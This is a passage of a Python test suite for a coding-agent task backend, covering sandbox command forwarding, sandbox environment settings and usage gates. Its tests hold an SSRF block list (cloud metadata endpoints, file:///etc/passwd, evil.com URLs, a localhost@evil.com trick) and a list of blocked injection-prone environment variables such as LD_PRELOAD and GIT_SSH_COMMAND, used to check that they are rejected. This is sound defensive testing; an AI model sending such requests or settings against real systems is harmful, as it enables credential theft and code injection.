            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": method, "params": {"requestId": "perm-1", "optionId": "allow"}}
            if method == "permission_response"
            else self._make_cancel(),
            format="json",
        )

        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["timeout"], timeout)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_omits_params_for_cancel(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {"cancelled": True}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel"},
            format="json",
        )

        call_kwargs = mock_post.call_args[1]
        self.assertNotIn("params", call_kwargs["json"])

    @parameterized.expand(
        [
            ("aws_metadata", "http://169.254.169.254/latest/meta-data/"),
            ("internal_service", "http://internal-api.company.com:8080"),
            ("file_scheme", "file:///etc/passwd"),
            ("ftp", "ftp://evil.com/file"),
            ("http_arbitrary", "http://evil.com/command"),
            ("https_arbitrary", "https://evil.com/command"),
            ("http_with_at_sign", "http://localhost@evil.com/"),
            ("cloud_metadata_gcp", "http://metadata.google.internal/"),
        ]
    )
    def test_command_blocks_ssrf_urls(self, _name, malicious_url):
        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url=malicious_url)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("Invalid sandbox URL", response.json()["error"])

    @parameterized.expand(
        [
            ("docker_localhost", "http://localhost:47821"),
            ("docker_127", "http://127.0.0.1:47821"),
            ("modal_run", "https://sb-abc123.modal.run"),
            ("modal_run_subdomain", "https://test-sandbox-xyz.modal.run"),
            ("modal_host", "https://sb-abc123.w.modal.host"),
            (
                "modal_host_connect_token",
                "https://a-ta-01kjnh54bc9wwbh7ydrk4yqq1d-b778iwq0t2a33tyjqdu6eyfjn.w.modal.host",
            ),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_allows_valid_sandbox_urls(self, _name, valid_url, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url=valid_url)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)

    @override_settings(
        SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY,
        HOGLAND_API_URL="https://hogland.prod-us.posthog.dev",
    )
    @patch("products.tasks.backend.presentation.views.api.internal_requests_session")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_to_hogland_sandbox_bypasses_egress_proxy(self, mock_post, mock_session_factory):
        # A hogland box-proxy URL resolves in-cluster to a private address the egress
        # proxy refuses (407), so the command must ride the proxy-bypassing session —
        # never the env-proxied module-level post.
        reset_sandbox_jwt_key_cache()
        session = mock_session_factory.return_value.__enter__.return_value
        self._mock_agent_response(session.post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(
            task, sandbox_url="https://hogland.prod-us.posthog.dev/v1/hogboxes/box-1/proxy/8080"
        )

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_post.assert_not_called()
        session.post.assert_called_once()
        self.assertEqual(
            session.post.call_args[0][0],
            "https://hogland.prod-us.posthog.dev/v1/hogboxes/box-1/proxy/8080/command",
        )

    def test_command_blocks_hogland_sandbox_url_when_unconfigured(self):
        # Regression: on a pod without HOGLAND_API_URL, a hogland box-proxy URL matches
        # no allowlist entry, so the command must be refused instead of proxied. This is
        # the exact failure that killed every own-subscription run on hogland sandboxes
        # (the credential_response died here with "Invalid sandbox URL").
        task = self.create_task()
        run = self._create_run_with_sandbox(
            task, sandbox_url="https://hogland.prod-us.posthog.dev/v1/hogboxes/box-1/proxy/8080"
        )

        with override_settings(HOGLAND_API_URL=None):
            response = self.client.post(
                self._command_url(task, run),
                self._make_cancel(),
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertIn("Invalid sandbox URL", response.json()["error"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.internal_requests_session")
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_to_modal_sandbox_keeps_env_proxied_post(self, mock_post, mock_session_factory):
        # Modal tunnel hosts are public: they keep the default (env-proxied) transport.
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task, sandbox_url="https://sb-abc123.modal.run")

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_session_factory.assert_not_called()
        mock_post.assert_called_once()

    def test_command_with_empty_state(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
        )

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_503_SERVICE_UNAVAILABLE)
        self.assertIn("No active sandbox", response.json()["error"])

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_accepts_id_zero(self, mock_post):
        reset_sandbox_jwt_key_cache()
        self._mock_agent_response(mock_post, {"jsonrpc": "2.0", "id": 0, "result": {}})

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            {"jsonrpc": "2.0", "method": "cancel", "id": 0},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        call_kwargs = mock_post.call_args[1]
        self.assertEqual(call_kwargs["json"]["id"], 0)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @patch("products.tasks.backend.presentation.views.api.http_requests.post")
    def test_command_generic_error_does_not_leak_details(self, mock_post):
        reset_sandbox_jwt_key_cache()
        mock_post.side_effect = RuntimeError("internal DNS resolve failed for secret-host.internal:8080")

        task = self.create_task()
        run = self._create_run_with_sandbox(task)

        response = self.client.post(
            self._command_url(task, run),
            self._make_cancel(),
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_502_BAD_GATEWAY)
        self.assertNotIn("secret-host", response.json()["error"])
        self.assertNotIn("DNS", response.json()["error"])
        self.assertEqual(response.json()["error"], "Failed to send command to agent server")


class TestSandboxEnvironmentAPI(BaseTaskAPITest):
    base_url = "/api/projects/@current/sandbox_environments/"

    def detail_url(self, env_id):
        return f"{self.base_url}{env_id}/"

    def test_create_environment(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "My Sandbox",
                "network_access_level": "custom",
                "allowed_domains": ["api.example.com"],
                "include_default_domains": True,
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["name"], "My Sandbox")
        self.assertEqual(data["network_access_level"], "custom")
        self.assertIn("api.example.com", data["allowed_domains"])
        self.assertIn("api.example.com", data["effective_domains"])
        self.assertIn("github.com", data["effective_domains"])

    def test_create_environment_rejects_invalid_allowed_domain(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "Invalid network policy",
                "network_access_level": "custom",
                "allowed_domains": ["https://example.com"],
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "allowed_domains")

    def test_create_environment_sets_created_by(self):
        response = self.client.post(
            self.base_url,
            {"name": "Test Env", "network_access_level": "full"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        env = SandboxEnvironment.objects.get(id=response.json()["id"])
        self.assertEqual(env.created_by, self.user)
        self.assertEqual(env.team, self.team)

    def test_list_environments(self):
        SandboxEnvironment.objects.create(team=self.team, name="Env 1", created_by=self.user)
        SandboxEnvironment.objects.create(team=self.team, name="Env 2", created_by=self.user)

        response = self.client.get(self.base_url)
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(len(response.json()["results"]), 2)

    def test_retrieve_environment_includes_effective_domains(self):
        env = SandboxEnvironment.objects.create(
            team=self.team,
            name="Detail Env",
            network_access_level="trusted",
            created_by=self.user,
        )
        response = self.client.get(self.detail_url(env.id))
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("effective_domains", response.json())

    @parameterized.expand([("user_environment", False), ("internal_environment", True)])
    def test_update_environment(self, _name, internal):
        env = SandboxEnvironment.objects.create(
            team=self.team,
            name="Old Name",
            created_by=self.user,
            private=False,
            internal=internal,
            environment_variables={"API_TOKEN": "old-tok-1"},
        )
        self.client.force_login(self.user)
        response = self.client.patch(
            self.detail_url(env.id),
            {
                "name": "New Name",
                "network_access_level": "custom",
                "allowed_domains": ["new.example.com"],
                "environment_variables": {"API_TOKEN": "new-tok-2"},
            },
            format="json",
        )
        env.refresh_from_db()
        if internal:
            self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
            self.assertEqual(env.name, "Old Name")
            self.assertEqual(env.allowed_domains, [])
        else:
            self.assertEqual(response.status_code, status.HTTP_200_OK)
            self.assertEqual(env.name, "New Name")
            self.assertEqual(env.allowed_domains, ["new.example.com"])
            log = ActivityLog.objects.get(scope="SandboxEnvironment", item_id=str(env.id), activity="updated")
            self.assertEqual(log.user, self.user)
            assert log.detail is not None
            self.assertEqual(log.detail["name"], "New Name")
            changes = {change["field"]: (change["before"], change["after"]) for change in log.detail["changes"]}
            self.assertEqual(
                changes,
                {
                    "name": ("Old Name", "New Name"),
                    "network_access_level": ("full", "custom"),
                    "allowed_domains": (None, ["new.example.com"]),
                    "environment_variables": ("masked", "masked"),
                },
            )
            serialized = json.dumps(list(ActivityLog.objects.filter(scope="SandboxEnvironment").values("detail")))
            self.assertNotIn("old-tok-1", serialized)
            self.assertNotIn("new-tok-2", serialized)

    @parameterized.expand([("user_environment", False), ("internal_environment", True)])
    def test_delete_environment(self, _name, internal):
        env = SandboxEnvironment.objects.create(
            team=self.team, name="To Delete", created_by=self.user, private=False, internal=internal
        )
        response = self.client.delete(self.detail_url(env.id))
        if internal:
            self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
            self.assertTrue(SandboxEnvironment.objects.filter(id=env.id).exists())
        else:
            self.assertEqual(response.status_code, status.HTTP_204_NO_CONTENT)
            self.assertFalse(SandboxEnvironment.objects.filter(id=env.id).exists())
            log = ActivityLog.objects.get(scope="SandboxEnvironment", item_id=str(env.id), activity="deleted")
            assert log.detail is not None
            self.assertEqual(log.detail["name"], "To Delete")

    @parameterized.expand(
        [
            ("shared", False, False, ["created", "updated", "updated", "deleted"], None, []),
            ("private", True, True, [], None, []),
            ("shared_to_private", False, True, ["created", "updated"], "Original", ["Renamed", "new.example.com"]),
            ("private_to_shared", True, False, ["updated", "updated", "deleted"], "Renamed", ["Original"]),
        ]
    )
    def test_environment_activity_skips_private_environments(
        self, _name, created_private, updated_private, expected_activities, transition_name, hidden_values
    ):
        response = self.client.post(
            self.base_url,
            {"name": "Original", "network_access_level": "full", "private": created_private},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        env_id = response.json()["id"]
        response = self.client.patch(
            self.detail_url(env_id),
            {
                "name": "Renamed",
                "private": updated_private,
                "network_access_level": "custom",
                "allowed_domains": ["new.example.com"],
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        response = self.client.patch(self.detail_url(env_id), {"name": "Renamed again"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(self.client.delete(self.detail_url(env_id)).status_code, status.HTTP_204_NO_CONTENT)

        logs = list(ActivityLog.objects.filter(scope="SandboxEnvironment", item_id=env_id).order_by("created_at"))
        self.assertEqual([log.activity for log in logs], expected_activities)
        if transition_name is not None:
            transition = next(log for log in logs if log.activity == "updated")
            assert transition.detail is not None
            self.assertEqual([change["field"] for change in transition.detail["changes"]], ["private"])
            self.assertEqual(transition.detail["name"], transition_name)
            serialized = json.dumps(transition.detail)
            for hidden in hidden_values:
                self.assertNotIn(hidden, serialized)

    def test_non_uuid_detail_path_returns_404(self):
        # A non-UUID id (e.g. a mistyped nested route matched as a pk) must 404, not 500.
        response = self.client.get(self.detail_url("custom_images"))
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_private_environment_only_visible_to_creator(self):
        other_user = User.objects.create_user(email="other@example.com", first_name="Other", password="password")
        self.organization.members.add(other_user)

        SandboxEnvironment.objects.create(team=self.team, name="Private", private=True, created_by=other_user)
        SandboxEnvironment.objects.create(team=self.team, name="My Private", private=True, created_by=self.user)

        response = self.client.get(self.base_url)
        names = [e["name"] for e in response.json()["results"]]
        self.assertIn("My Private", names)
        self.assertNotIn("Private", names)

    def test_public_environment_visible_to_all(self):
        other_user = User.objects.create_user(email="other2@example.com", first_name="Other2", password="password")
        self.organization.members.add(other_user)

        SandboxEnvironment.objects.create(team=self.team, name="Public Env", private=False, created_by=other_user)

        response = self.client.get(self.base_url)
        names = [e["name"] for e in response.json()["results"]]
        self.assertIn("Public Env", names)

    def test_full_access_returns_empty_effective_domains(self):
        response = self.client.post(
            self.base_url,
            {"name": "Full", "network_access_level": "full"},
            format="json",
        )
        self.assertEqual(response.json()["effective_domains"], [])

    def test_trusted_returns_default_domains(self):
        from products.tasks.backend.constants import DEFAULT_TRUSTED_DOMAINS

        response = self.client.post(
            self.base_url,
            {"name": "Trusted", "network_access_level": "trusted"},
            format="json",
        )
        self.assertEqual(response.json()["effective_domains"], DEFAULT_TRUSTED_DOMAINS)

    def test_custom_without_defaults_returns_only_custom(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "Custom Only",
                "network_access_level": "custom",
                "allowed_domains": ["only-this.com"],
                "include_default_domains": False,
            },
            format="json",
        )
        self.assertEqual(response.json()["effective_domains"], ["only-this.com"])

    def test_invalid_env_var_key_rejected(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "Bad Env Vars",
                "network_access_level": "full",
                "environment_variables": {"123invalid": "value"},
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand(
        [
            ("NODE_OPTIONS",),
            ("LD_PRELOAD",),
            ("LD_LIBRARY_PATH",),
            ("DYLD_INSERT_LIBRARIES",),
            ("BASH_ENV",),
            ("GIT_SSH_COMMAND",),
            ("GIT_CONFIG_KEY_0",),
            ("GIT_CONFIG_VALUE_0",),
        ]
    )
    def test_blocked_process_control_env_var_key_rejected(self, key):
        response = self.client.post(
            self.base_url,
            {
                "name": "Dangerous Env Vars",
                "network_access_level": "full",
                "environment_variables": {key: "value"},
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @parameterized.expand(
        [
            ("GITHUB_TOKEN",),
            ("POSTHOG_PERSONAL_API_KEY",),
            ("JWT_PUBLIC_KEY",),
        ]
    )
    def test_reserved_env_var_key_rejected(self, key):
        response = self.client.post(
            self.base_url,
            {
                "name": "Reserved Env Vars",
                "network_access_level": "full",
                "environment_variables": {key: "value"},
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_environment_variables_never_returned(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "Secret Env",
                "network_access_level": "custom",
                "allowed_domains": ["example.com"],
                "include_default_domains": True,
                "environment_variables": {"SECRET_KEY": "supersecret", "API_TOKEN": "tok"},
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertNotIn("environment_variables", data)
        self.assertTrue(data["has_environment_variables"])
        self.assertEqual(data["environment_variable_keys"], ["API_TOKEN", "SECRET_KEY"])

        detail = self.client.get(self.detail_url(data["id"])).json()
        self.assertNotIn("environment_variables", detail)
        self.assertTrue(detail["has_environment_variables"])
        self.assertEqual(detail["environment_variable_keys"], ["API_TOKEN", "SECRET_KEY"])

        # The settings page edits an environment straight off the list, so a list row that
        # omits these reads as an environment with nothing set however much was saved.
        listed = next(env for env in self.client.get(self.base_url).json()["results"] if env["id"] == data["id"])
        self.assertNotIn("environment_variables", listed)
        self.assertTrue(listed["has_environment_variables"])
        self.assertEqual(listed["environment_variable_keys"], ["API_TOKEN", "SECRET_KEY"])
        self.assertTrue(listed["include_default_domains"])

    def test_has_environment_variables_false_when_empty(self):
        response = self.client.post(
            self.base_url,
            {"name": "No Vars", "network_access_level": "full"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertFalse(response.json()["has_environment_variables"])
        self.assertEqual(response.json()["environment_variable_keys"], [])

    def test_custom_with_defaults_merges_without_duplicates(self):
        response = self.client.post(
            self.base_url,
            {
                "name": "Dedup Test",
                "network_access_level": "custom",
                "allowed_domains": ["github.com", "custom.io"],
                "include_default_domains": True,
            },
            format="json",
        )
        effective = response.json()["effective_domains"]
        self.assertEqual(effective.count("github.com"), 1)
        self.assertIn("custom.io", effective)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_task_stores_sandbox_environment_id_in_state(self, mock_workflow):
        task = self.create_task()
        task.created_by = self.user
        task.repository = "org/repo"
        task.github_integration = Integration.objects.create(team=self.team, kind="github")
        task.save()

        env = SandboxEnvironment.objects.create(
            team=self.team, name="Test Env", network_access_level="trusted", created_by=self.user
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background", "sandbox_environment_id": str(env.id)},
            format="json",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        task_run = TaskRun.objects.filter(task=task).latest("created_at")
        self.assertEqual(task_run.state.get("sandbox_environment_id"), str(env.id))

        task.refresh_from_db()
        self.assertEqual((task.state or {})["mobile_push_user_ids"], [self.user.id])

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_task_rejects_invalid_sandbox_environment_id(self, mock_workflow):
        task = self.create_task()
        task.repository = "org/repo"
        task.github_integration = Integration.objects.create(team=self.team, kind="github")
        task.save()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background", "sandbox_environment_id": str(uuid.uuid4())},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_task_rejects_other_team_sandbox_environment(self, mock_workflow):
        task = self.create_task()
        task.repository = "org/repo"
        task.github_integration = Integration.objects.create(team=self.team, kind="github")
        task.save()

        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        env = SandboxEnvironment.objects.create(
            team=other_team, name="Other Team Env", network_access_level="full", created_by=self.user
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background", "sandbox_environment_id": str(env.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_task_without_sandbox_environment_backward_compatible(self, mock_workflow):
        task = self.create_task()
        task.repository = "org/repo"
        task.github_integration = Integration.objects.create(team=self.team, kind="github")
        task.save()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        task_run = TaskRun.objects.filter(task=task).latest("created_at")
        self.assertNotIn("sandbox_environment_id", task_run.state)


class TestCloudUsageGate(BaseTaskAPITest):
    def _cloud_run(self, task, status_value=TaskRun.Status.QUEUED):
        return TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=status_value,
        )

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    def test_start_run_report_discussion_rejects_unsupported_origin(self, _mock_internal_team):
        from products.signals.backend.models import SignalReport

        self._desktop_access_enabled = False
        report = SignalReport.objects.create(team=self.team)
        integration = Integration.objects.create(team=self.team, kind="github", config={}, sensitive_config={})
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Blocked discussion",
                "description": "Discuss the report",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "signal_report_task_relationship": "discussion",
                "start_run": True,
                "github_integration": integration.id,
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST, response.json())
        self.assertFalse(Task.objects.filter(title="Blocked discussion").exists())

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_start_run_create_without_code_access_creates_no_task(self, mock_gate, _mock_internal_team):
        self.set_tasks_feature_flag(False)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Blocked task", "description": "Run work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertFalse(Task.objects.filter(title="Blocked task").exists())
        mock_gate.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_start_run_signal_implementation_rejects_unsupported_origin(self, mock_gate, _mock_internal_team):
        from products.signals.backend.models import SignalReport

        self.set_tasks_feature_flag(False)
        report = SignalReport.objects.create(team=self.team)

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Blocked task",
                "description": "Run work",
                "origin_product": "signal_report",
                "signal_report": str(report.id),
                "start_run": True,
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertFalse(Task.objects.filter(title="Blocked task").exists())
        mock_gate.assert_not_called()

    @patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_start_run_create_over_limit_creates_no_task(self, mock_gate, _mock_internal_team):
        mock_gate.return_value = self.OVER_LIMIT

        response = self.client.post(
            "/api/projects/@current/tasks/",
            {"title": "Blocked task", "description": "Run work", "start_run": True},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertFalse(Task.objects.filter(title="Blocked task").exists())

    @patch("products.tasks.backend.facade.api.warm_task_sandbox")
    @patch("products.tasks.backend.presentation.views.api.TaskViewSet._warm_enabled", return_value=True)
    def test_warm_without_code_access_returns_403_before_provisioning(self, _mock_warm_enabled, mock_warm):
        self.set_tasks_feature_flag(False)

        response = self.client.post(
            "/api/projects/@current/tasks/warm/",
            {"repository": "posthog/posthog", "github_integration": 123},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_warm.assert_not_called()

    @patch("products.tasks.backend.facade.api.warm_task_sandbox")
    @patch("products.tasks.backend.presentation.views.api.TaskViewSet._warm_enabled", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_warm_repo_less_over_limit_returns_429_and_does_not_provision(
        self, mock_gate, _mock_warm_enabled, mock_warm
    ):
        mock_gate.return_value = self.OVER_LIMIT

        response = self.client.post("/api/projects/@current/tasks/warm/", {}, format="json")

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")
        mock_warm.assert_not_called()

    @override_settings(DEBUG=False)
    @patch("products.tasks.backend.facade.api.warm_task_sandbox")
    @patch("products.tasks.backend.presentation.views.api.TaskViewSet._warm_enabled", return_value=True)
    @patch("products.tasks.backend.feature_flags.posthoganalytics.feature_enabled", return_value=False)
    @patch("products.tasks.backend.feature_flags.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    def test_warm_rejects_a_gated_model_the_caller_cannot_access(
        self, _mock_required_flag, mock_feature_enabled, _mock_warm_enabled, mock_warm
    ):
        # Warming boots a sandbox and starts the agent on this model, so it bills like a run.
        response = self.client.post(
            "/api/projects/@current/tasks/warm/",
            {"runtime_adapter": "claude", "model": "moonshotai/kimi-k3"},
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "model"
        assert mock_feature_enabled.call_args.args[0] == GATED_MODEL_FLAG
        mock_warm.assert_not_called()

    @override_settings(DEBUG=False)
    @patch("products.tasks.backend.feature_flags.posthoganalytics.feature_enabled", return_value=False)
    @patch("products.tasks.backend.feature_flags.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    def test_create_rejects_a_gated_model_hint(self, _mock_required_flag, mock_feature_enabled):
        # The create hint is write-only, but it is what selects a warm Run to activate,
        # so a gated value here would run the gated model without ever reaching run_task.
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Gated",
                "description": "Gated",
                "runtime_adapter": "claude",
                "model": "moonshotai/kimi-k3",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "model"
        assert mock_feature_enabled.call_args.args[0] == GATED_MODEL_FLAG
        assert not Task.objects.filter(title="Gated").exists()

    def _inbox_task(self, origin: Task.OriginProduct, *, source_columns: bool = False) -> Task:
        from products.signals.backend.models import SignalReport

        task = self.create_task()
        task.origin_product = origin
        if origin == Task.OriginProduct.SIGNAL_REPORT:
            self._link_report(task, SignalReport.objects.create(team=self.team), source_columns=source_columns)
        task.save()
        return task

    def _link_report(self, task: Task, report, *, source_columns: bool) -> None:
        if source_columns:
            task.source_kind = "signal_report"
            task.source_id = str(report.id)
        else:
            task.signal_report = report

    def _create_pr_task(
        self,
        *,
        relationship: str = "implementation",
        link_other_report: bool = False,
        report_in_other_team: bool = False,
        source_columns: bool = False,
    ) -> Task:
        # `record_report_task` writes this row on the manual and the auto-start path.
        from products.signals.backend.models import SignalReport, SignalReportTask

        report_team = (
            Team.objects.create(organization=self.organization, name="Report Team")
            if report_in_other_team
            else self.team
        )
        report = SignalReport.objects.create(team=report_team)
        task = self.create_task()
        task.origin_product = Task.OriginProduct.SIGNAL_REPORT
        self._link_report(task, report, source_columns=source_columns)
        task.repository = "posthog/posthog"
        task.save()
        SignalReportTask.objects.create(
            team=self.team,
            report=SignalReport.objects.create(team=self.team) if link_other_report else report,
            task=task,
            relationship=relationship,
        )
        return task

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_without_code_access_returns_403_before_usage_check(self, mock_gate, mock_workflow):
        self.set_tasks_feature_flag(False)
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())
        mock_gate.assert_not_called()
        mock_workflow.assert_not_called()

    @parameterized.expand([True, False])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_task_bound_internal_run_cannot_start_cloud_run(self, same_task, mock_gate, mock_workflow):
        self.set_tasks_feature_flag(False)
        bound_task = self.create_task()
        target_task = bound_task if same_task else self.create_task()
        client = self._sandbox_oauth_client(bound_task.id, internal_scope=True)

        response = client.post(
            f"/api/projects/@current/tasks/{target_task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertFalse(TaskRun.objects.filter(task=target_task).exists())
        mock_gate.assert_not_called()
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_forged_signal_report_origin_without_report_still_403s(self, mock_gate, mock_workflow):
        # `origin_product` is client input on task create, so an FK-less signal_report claim
        # must not bypass the waitlist — only a real team-scoped report link exempts a task.
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        task.origin_product = Task.OriginProduct.SIGNAL_REPORT
        task.save()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_for_any_deactivated_org_is_forbidden_without_gateway_check(self, mock_gate):
        self.organization.is_active = False
        self.organization.is_not_active_reason = "Past due invoice"
        self.organization.save()
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
